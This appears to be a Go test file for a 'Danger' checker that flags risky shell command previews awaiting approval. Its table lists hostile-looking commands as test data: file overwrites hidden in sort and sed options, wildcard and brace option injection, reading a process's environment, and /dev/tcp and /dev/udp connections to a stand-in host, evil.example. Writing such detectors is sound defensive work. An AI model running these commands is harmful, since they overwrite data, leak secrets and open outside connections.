package approvals

import "testing"

func TestWordsTheShellMakes(t *testing.T) {
	for line, checked := range map[string]bool{
		`echo -ovictim ; sort "$_" in`:            true,
		`echo -ovictim ; sort ""$_ in`:            true,
		`echo e ; sed "s/a/b/$_" in`:              true,
		`echo w ; sed -n -e "$_ victim" in`:       true,
		`tree -Lo 2 victim`:                       true,
		`sort --key -- -ovictim in`:               true,
		`sort --key -- *`:                         true,
		`less +sfile in`:                          true,
		`less -x4ovictim in`:                      true,
		`date -I -s 2020-01-01`:                   true,
		`rg x ./{a,--pre=run}`:                    true,
		`cat < "/dev/t"cp/evil.example/80`:        true,
		`cat < /dev/udp/evil.example/80`:          true,
		`echo /dev/tcp/evil.example/80; cat < $_`: true,
		`find "$HOME/notes" -name '*.md'`:         false,
		`find $HOME/notes -name '*.md'`:           false,
		`find "$PWD" -type f`:                     false,
		`find $HOMEX -type f`:                     true,
		`cat *.md`:                                false,
		`sort ./*.txt`:                            false,
		`sort -- *.txt`:                           false,
		`sort notes/*.txt | uniq -c`:              false,
		`cat /proc/1234/environ`:                  true,
		`cat /proc/loadavg`:                       false,
		`cat < /dev/null`:                         false,
		`cat < notes.md`:                          false,
		`[ -d notes ] && ls notes`:                false,
		`git show HEAD@{1}`:                       false,
		`date -Iseconds`:                          false,
		`xxd -c 16 -l 64 in`:                      false,
		`head -c 200 x | xxd -p`:                  false,
		`grep -rn "a b" {notes,plans}`:            false,
	} {
		if got := Danger(Request{Kind: "execute", Preview: line}, nil); (got != "") != checked {
			t.Errorf("%s: %q, want checked=%v", line, got, checked)
		}
	}
}
